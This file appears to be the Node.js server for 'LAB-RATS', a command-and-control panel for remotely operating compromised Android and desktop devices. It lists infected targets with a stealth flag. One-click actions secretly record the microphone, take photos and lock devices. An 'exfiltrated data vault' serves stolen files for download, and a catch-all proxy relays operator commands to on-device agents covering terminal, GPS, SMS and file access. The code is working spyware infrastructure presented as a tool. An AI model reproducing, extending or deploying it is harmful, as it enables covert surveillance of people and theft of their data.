            const isDesktopTarget = (d.brand && (d.brand.toLowerCase().includes('win') || d.brand.toLowerCase().includes('darwin') || d.brand.toLowerCase().includes('mac') || d.brand.toLowerCase().includes('linux'))) ||
                                   (d.deviceId && (d.deviceId.toLowerCase().startsWith('win') || d.deviceId.toLowerCase().startsWith('dar') || d.deviceId.toLowerCase().startsWith('lin')));

            const actionsDropdownHtml = isDesktopTarget ? '' : `
                        <select onchange="dispatchQuickCommand(${jsAttr(d.deviceId)}, this.value); this.selectedIndex=0;" style="background: rgba(0,242,255,0.08) !important; color: var(--neon-cyan) !important; border: 1px solid var(--neon-cyan) !important; font-size: 0.65rem !important; padding: 4px 6px !important; border-radius: 6px !important; cursor: pointer; outline: none; width: auto !important; height: auto !important;">
                            <option value="" disabled selected>⚡ ACTIONS</option>
                            <option value="mic">🎙️ Record Mic (60s)</option>
                            <option value="flashlight">🔦 Toggle Flashlight</option>
                            <option value="blackout">🕶️ Toggle Blackout</option>
                            <option value="lock">🔒 Toggle Lock</option>
                            <option value="volume">🔊 Max Vol + Vibrate</option>
                            <option value="photo">📷 Quick Photo (Rear)</option>
                        </select>
                        ${dropdownGreenLight}`;

            return `
            <tr>
                <td style="font-family: monospace; color: var(--neon-cyan); white-space: nowrap !important; vertical-align: middle;">
                    <div style="display: inline-flex; align-items: center; gap: 5px; vertical-align: middle;">
                        <span onclick="renameDevice(${jsAttr(d.deviceId)}, ${jsAttr(d.alias || '')})" style="cursor:pointer; font-size:0.6rem; opacity:0.75; transition:opacity 0.2s; line-height:1; user-select:none;" onmouseover="this.style.opacity=1" onmouseout="this.style.opacity=0.75" title="Rename Target">✏️</span>
                        <span>${esc(displayName)}</span><span style="color:#666; font-size:0.68rem;">${esc(subName)}</span>
                    </div>
                </td>
                <td style="vertical-align: middle; white-space: nowrap !important;">${esc(d.model || 'SM-F731W')}</td>
                <td style="vertical-align: middle; white-space: nowrap !important;">${esc(isDesktopTarget ? (d.os || 'Desktop') : 'Android ' + (d.os || '16'))}</td>
                <td style="vertical-align: middle; white-space: nowrap !important;">${esc(d.battery || '100%')}</td>
                <td style="font-family: monospace; color: var(--neon-green); vertical-align: middle; white-space: nowrap !important;">${formattedEndpoint}</td>
                <td style="vertical-align: middle;">${statusBadge}</td>
                <td style="vertical-align: middle;">${d.stealth ? '<span style="color:var(--neon-orange)">STEALTH</span>' : '<span style="color:var(--neon-green)">NORMAL</span>'}</td>
                <td class="c2-last-seen" data-ts="${esc(d.lastSeen || '')}" style="font-size: 0.72rem; color: #aaa; vertical-align: middle;">${esc(formatTime(d.lastSeen))}</td>
                <td style="vertical-align: middle; white-space: nowrap;">
                    <div style="display: inline-flex; align-items: center; gap: 8px;">
                        <a href="/proxy/?deviceId=${encodeURIComponent(d.deviceId)}" style="background: var(--neon-cyan); color: #000; padding: 5px 10px; border-radius: 6px; text-decoration: none; font-weight: bold; font-size: 0.65rem; display: inline-block;">CONNECT</a>
                        ${actionsDropdownHtml}
                    </div>
                </td>
            </tr>
            `;
        }).join('');

    let exfilHtml = exfiltratedFiles.length === 0 ?
        '<tr><td colspan="5" style="text-align: center; color: #888; padding: 20px;">NO EXFILTRATED DATA RECEIVED YET</td></tr>' :
        exfiltratedFiles.map(f => {
            const devObj = devices.get(f.deviceId);
            const devLabel = devObj ? ((devObj.alias && devObj.alias.trim()) ? devObj.alias.trim() : (devObj.brand || f.deviceId)) : f.deviceId;
            const durText = f.duration ? ` &bull; DUR: ${esc(f.duration)}` : '';
            return `
            <tr>
                <td style="font-family: monospace; color: var(--neon-cyan); vertical-align: middle;">
                    <div>${esc(f.originalName)}</div>
                    <div class="c2-timestamp" data-ts="${esc(f.timestamp)}" style="font-size: 0.62rem; color: var(--neon-green); opacity: 0.85; margin-top: 2px;">${esc(f.timestamp)}</div>
                </td>
                <td style="vertical-align: middle; color: #aaa;">${esc(devLabel)}</td>
                <td style="vertical-align: middle; font-family: monospace;">${esc(formatFileSize(f.size))}</td>
                <td class="c2-timestamp" data-ts="${esc(f.timestamp)}" style="font-size: 0.68rem; color: #aaa; vertical-align: middle;">${esc(f.timestamp)}</td>
                <td style="vertical-align: middle; white-space: nowrap;">
                    <div style="display: inline-flex; align-items: center; gap: 6px;">
                        <a href="/c2/downloads/${encodeURIComponent(f.filename)}" download="${esc(f.originalName)}" style="background: var(--neon-green); color: #000; padding: 5px 12px; border-radius: 6px; text-decoration: none; font-weight: bold; font-size: 0.65rem; display: inline-block;">DOWNLOAD</a>
                        <button onclick="deleteExfil(${jsAttr(f.id)})" style="background: rgba(255,49,49,0.15) !important; border: 1px solid var(--danger) !important; color: var(--danger) !important; padding: 5px 12px !important; border-radius: 6px !important; font-weight: bold !important; font-size: 0.65rem !important; cursor: pointer; outline: none; margin: 0 !important; width: auto !important; height: auto !important; display: inline-block !important;">DELETE</button>
                    </div>
                </td>
            </tr>
            `;
        }).join('');

    const html = `<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>LAB-RATS | C2 COMMAND RELAY</title>
    <link href="https://fonts.googleapis.com/css2?family=Aldrich&family=JetBrains+Mono:wght@400;700&family=Orbitron:wght@400;700;900&display=swap" rel="stylesheet">
    <link rel="stylesheet" href="/c2/style.css?v=${Date.now()}">
    <style>
        .c2-header-img {
            width: 75% !important;
            max-width: 810px !important;
            height: auto !important;
            margin-top: 0px !important;
            margin-bottom: 8px !important;
            margin-left: auto !important;
            margin-right: auto !important;
            display: block !important;
            object-fit: contain !important;
            position: relative !important;
            top: 0 !important;
        }
        @media (max-width: 768px) {
            .container { padding-top: 15px !important; }
            .header { width: 100% !important; margin: 0 auto !important; padding: 0 !important; }
            .c2-header-img, .header img { transform: none !important; width: 98% !important; max-width: 470px !important; height: auto !important; margin: -10px auto 5px auto !important; display: block !important; }
            .header div { margin-top: 0px !important; font-size: 0.55rem !important; letter-spacing: 1px !important; }
            .nav { margin-top: 10px !important; }
            .card { margin-top: 10px !important; }
        }
        @media (min-width: 1024px) { body { zoom: 0.9; } }
        .container { max-width: 1400px !important; width: 95% !important; margin: 0 auto !important; }
        .card { padding: 22px !important; overflow: visible !important; width: 100% !important; }
        table { width: 100% !important; border-collapse: separate !important; border-spacing: 0 6px !important; table-layout: auto !important; }
        th { padding: 10px 10px !important; color: var(--neon-cyan) !important; font-family: 'Orbitron', sans-serif !important; font-size: 0.78rem !important; letter-spacing: 1px !important; text-transform: uppercase !important; white-space: nowrap !important; vertical-align: middle !important; }
        td { padding: 10px 10px !important; font-size: 0.78rem !important; white-space: nowrap !important; vertical-align: middle !important; }
    </style>
</head>
<body>
    <div class="container" style="padding-top: 2cm !important;">
        <div class="header" style="text-align:center; padding-top: 0px !important; margin-bottom: 12px !important;">
            <img src="/c2/render_c2_header.png?v=${Date.now()}" class="c2-header-img" alt="LAB-RATS Header">
            <div style="font-size: 0.6rem; color: var(--neon-cyan); letter-spacing: 3px; text-transform: uppercase; margin-top: 4px; margin-bottom: 12px; text-align: center; font-family: 'Orbitron', sans-serif;">SYSTEM STATUS: <span style="color:#39ff14;">ONLINE</span> &nbsp;//&nbsp; ACTIVE TARGETS: <span style="color:#00f2ff; font-weight:bold;">${onlineCount} / ${deviceList.length}</span> &nbsp;//&nbsp; TIMEZONE: <span id="c2-tz-display" style="color:#ffff00;">${esc(getLocalTimezoneDisplay())}</span></div>
            <script>try { const tz = Intl.DateTimeFormat().resolvedOptions().timeZone; if (tz) { const el = document.getElementById('c2-tz-display'); if (el) el.textContent = tz; } } catch(e) {}</script>
        </div>

        <div class="card" style="margin-top: 10px !important; border-left: 3px solid var(--neon-cyan); padding-bottom: 20px !important; margin-bottom: 25px !important;">
            <h2 style="text-align: center; color: var(--neon-cyan); margin-bottom: 20px;">CONNECTED_TARGETS</h2>
            <div style="width: 100%; overflow-x: auto; margin-bottom: 15px;">
                <table>
                    <thead>
                        <tr>
                            <th>DEVICE ID</th>
                            <th>MODEL</th>
                            <th>OS VERSION</th>
                            <th>BATTERY</th>
                            <th>ENDPOINT IP</th>
                            <th>STATUS</th>
                            <th>PROFILE</th>
                            <th>LAST CHECK-IN</th>
                            <th>ACTION</th>
                        </tr>
                    </thead>
                    <tbody>
                        ${devicesHtml}
                    </tbody>
                </table>
            </div>
            <div style="text-align: center; margin-top: 20px;">
                <button class="btn" onclick="location.reload()" style="padding: 10px 30px; font-size: 0.75rem; display: inline-block; margin: 0 auto;">REFRESH TARGETS</button>
            </div>
        </div>

        <!-- EXFILTRATED DATA VAULT CARD -->
        <div class="card" style="margin-top: 25px; border-left: 3px solid var(--neon-cyan);">
            <div style="text-align: center; margin-bottom: 20px;">
                <h2 style="margin: 0 auto 5px auto; color: var(--neon-cyan); text-align: center;">EXFILTRATED_DATA_VAULT</h2>
                <span style="font-size: 0.7rem; color: #aaa; display: block; text-align: center;">TOTAL PAYLOADS: <b style="color: var(--neon-green);">${exfiltratedFiles.length}</b></span>
            </div>
            <div style="width: 100%;">
                <table>
                    <thead>
                        <tr>
                            <th>FILE NAME</th>
                            <th>TARGET DEVICE</th>
                            <th>FILE SIZE</th>
                            <th>TIMESTAMP</th>
                            <th>ACTION</th>
                        </tr>
                    </thead>
                    <tbody>
                        ${exfilHtml}
                    </tbody>
                </table>
            </div>
            <div style="text-align: center; margin-top: 20px;">
                <button class="btn" onclick="location.reload()" style="padding: 10px 30px; font-size: 0.75rem; display: inline-block; margin: 0 auto;">REFRESH VAULT</button>
            </div>
        </div>

        <!-- FOOTER CARD -->
        <div class="card footer-card" style="border-left: 3px solid var(--neon-cyan) !important; padding: 10px 16px !important; margin-top: 35px !important; margin-bottom: 25px !important; text-align: center !important; background: rgba(4, 10, 18, 0.92) !important; border: 1px solid rgba(0, 242, 255, 0.3) !important; border-radius: 12px !important; box-shadow: 0 0 15px rgba(0, 242, 255, 0.08) !important;">
            <div style="font-family: 'Orbitron', sans-serif !important; font-size: 0.72rem !important; color: var(--neon-cyan) !important; letter-spacing: 1px !important; text-align: center !important;">
                &copy;K4N3CO.LABS 2026 &nbsp;//&nbsp; "The one's who MIND don't matter... The one's who MATTER don't mind..." &nbsp;//&nbsp; Push the Limits
            </div>
        </div>
    </div>
    <script>
    function showToast(e, t = "info") {
      let o = document.getElementById("c2-toast");
      if (!o) {
        o = document.createElement("div");
        o.id = "c2-toast";
        o.style.cssText = "position: fixed; bottom: 15%; left: 50%; transform: translateX(-50%); background: rgba(15,15,25,0.98); border: 1px solid var(--neon-cyan); color: #fff; padding: 16px 32px; border-radius: 12px; z-index: 10000; font-size: 0.9rem; text-align: center; min-width: 320px; box-shadow: 0 20px 60px rgba(0,0,0,0.9), 0 0 20px rgba(0,242,255,0.1); transition: all 0.5s cubic-bezier(0.175, 0.885, 0.32, 1.275); opacity: 0; display: none; font-family: Orbitron, sans-serif; letter-spacing: 1px;";
        document.body.appendChild(o);
      }
      o.style.borderColor = (t === "error") ? "var(--danger)" : "var(--neon-cyan)";
      o.innerHTML = e;
      o.style.display = "block";
      setTimeout(() => {
        o.style.opacity = "1";
        o.style.bottom = "20%";
      }, 10);
      setTimeout(() => {
        o.style.opacity = "0";
        o.style.bottom = "15%";
        setTimeout(() => o.style.display = "none", 300);
      }, 3800);
    }

    function renameDevice(deviceId, currentAlias) {
        const newName = prompt('Enter custom name/alias for target device:', currentAlias || '');
        if (newName !== null) {
            fetch('/api/rename-device', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ deviceId: deviceId, alias: newName.trim() })
            })
            .then(r => r.json())
            .then(data => {
                if (data.success) {
                    showToast("DEVICE_RENAMED");
                    setTimeout(() => location.reload(), 800);
                } else {
                    showToast('Failed to update name: ' + (data.error || 'Unknown error'), "error");
                }
            })
            .catch(err => showToast('Network error updating device name.', "error"));
        }
    }

    function dispatchQuickCommand(deviceId, action) {
        if (!action) return;

        let path = '/';
        let label = '';

        if (action === 'mic') {
            path = '/audio/mic/start?duration=60';
            label = 'Record Mic (60s)';
        } else if (action === 'flashlight') {
            path = '/device/flashlight';
            label = 'Toggle Flashlight';
        } else if (action === 'blackout') {
            path = '/ghost/interact?action=blackout';
            label = 'Toggle Blackout';
        } else if (action === 'lock') {
            path = '/ghost/lock';
            label = 'Toggle System Lock';
        } else if (action === 'volume') {
            path = '/device/max-volume';
            label = 'Max Volume & Alarm';
        } else if (action === 'photo') {
            path = '/camera/photo?cam=0';
            label = 'Quick Photo (Rear)';
        }

        const fullUrl = '/proxy' + path + (path.includes('?') ? '&' : '?') + 'deviceId=' + encodeURIComponent(deviceId);
        fetch(fullUrl)
            .then(r => {
                if (r.ok) {
                    showToast('[DISPATCH_SUCCESS] Command "' + label + '" executed.');
                    setTimeout(() => location.reload(), 2000);
                } else {
                    showToast('Dispatch failed (Status ' + r.status + ')', 'error');
                }
            })
            .catch(err => showToast('Network error dispatching command.', 'error'));
    }

    function deleteExfil(id) {
        if (confirm('Permanently delete this exfiltrated payload file from C2 Vault?')) {
            fetch('/api/delete-exfil', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ id })
            })
            .then(r => r.json())
            .then(data => {
                if (data.success) {
                    showToast("PAYLOAD_DELETED");
                    setTimeout(() => location.reload(), 800);
                } else {
                    showToast('Failed to delete file: ' + (data.error || 'Unknown error'), "error");
                }
            })
            .catch(err => showToast('Network error deleting file.', "error"));
        }
    }
    </script>
    <script src="/c2/script.js?v=${Date.now()}"></script>
</body>
</html>`;

    res.send(html);
});

// Catch-All Device Proxy Handler (Proxies all module tabs: /terminal, /ghost, /camera, /gps, /files, /sms, etc.)
app.all('*', (req, res) => {
    if (req.path === '/favicon.ico') return res.status(404).end();

    let deviceId = req.query.deviceId;
    if (!deviceId && req.headers.cookie) {
        deviceId = getCookie(req.headers.cookie, 'labrats_route');
    }
    if (!deviceId) {
        deviceId = lastActiveDeviceId;
    }

    if (!deviceId && devices.size > 0) {
        let latestDevice = null;
        let latestTime = 0;
        for (const [id, dev] of devices.entries()) {
            const t = new Date(dev.lastSeen || 0).getTime();
            if (t > latestTime) {
                latestTime = t;
                latestDevice = id;
            }
        }
        deviceId = latestDevice || Array.from(devices.keys())[0];
	}

    if (deviceId) {
        lastActiveDeviceId = deviceId;
        // Relay-only routing cookie; never forwarded to the agent (see forwardableCookieHeader).
        appendSetCookie(res, `labrats_route=${encodeURIComponent(deviceId)}; Path=/; SameSite=Lax; HttpOnly`);
    }

    const requestId = Math.random().toString(36).substring(7);
    let relayPath = req.originalUrl.replace('/proxy', '') || '/';
    if (!relayPath.startsWith('/')) relayPath = '/' + relayPath;

    const pendingEntry = { res, path: relayPath, deviceId, timeout: null };
    pendingResponses.set(requestId, pendingEntry);

    let requestBody = '';
    const contentType = req.headers['content-type'] || '';
    if (req.method === 'POST' || req.method === 'PUT' || req.method === 'PATCH') {
        if (typeof req.body === 'string') {
            requestBody = req.body;
        } else if (req.body && typeof req.body === 'object') {
            if (contentType.includes('application/json')) {
                requestBody = JSON.stringify(req.body);
            } else {
                requestBody = new URLSearchParams(req.body).toString();
            }
        }
    }

    const forwardedCookie = forwardableCookieHeader(req.headers.cookie || '');
    const cmdObj = {
        type: 'request',
        id: requestId,
        method: req.method,
        path: relayPath,
        cookie: forwardedCookie,
        headers: {
            'Cookie': forwardedCookie,
            'Content-Type': contentType || 'application/x-www-form-urlencoded'
        },
        body: requestBody,
        contentType: contentType || 'application/x-www-form-urlencoded'
    };

    dispatchCommand(deviceId, cmdObj);

    pendingEntry.timeout = setTimeout(() => {
        if (pendingResponses.has(requestId)) {
            pendingResponses.delete(requestId);
            if (!res.headersSent) res.status(504).send('<!DOCTYPE html><html><body style="background:#02080d;color:#ff3131;font-family:monospace;padding:40px;text-align:center;"><h2>TUNNEL_GATEWAY_TIMEOUT</h2><p>Device is offline or not polling.</p></body></html>');
        }
    }, 25000);
});

const http = require('http');
const WebSocket = require('ws');

const server = http.createServer(app);
const wss = new WebSocket.Server({ server, path: '/ws' });
let wsKeepAliveInterval = null;

// 25s Ping/Pong Keep-Alive Interval to prevent Render / Railway / Fly.io proxy timeouts
function startServer(port = PORT) {
    wsKeepAliveInterval = setInterval(() => {
        wss.clients.forEach(ws => {
            if (ws.isAlive === false) return ws.terminate();
            ws.isAlive = false;
            ws.ping();
        });
    }, 25000);
    return server.listen(port, '0.0.0.0', () => {
        console.log(`[LAB-RATS C2 BACKEND] Listening on port ${port}`);
    });
}

wss.on('connection', (ws) => {
    ws.isAlive = true;
    ws.on('pong', () => { ws.isAlive = true; });
});

wss.on('close', () => {
    if (wsKeepAliveInterval) clearInterval(wsKeepAliveInterval);
});

if (require.main === module) {
    startServer();
}

module.exports = { app, server, startServer, wss };
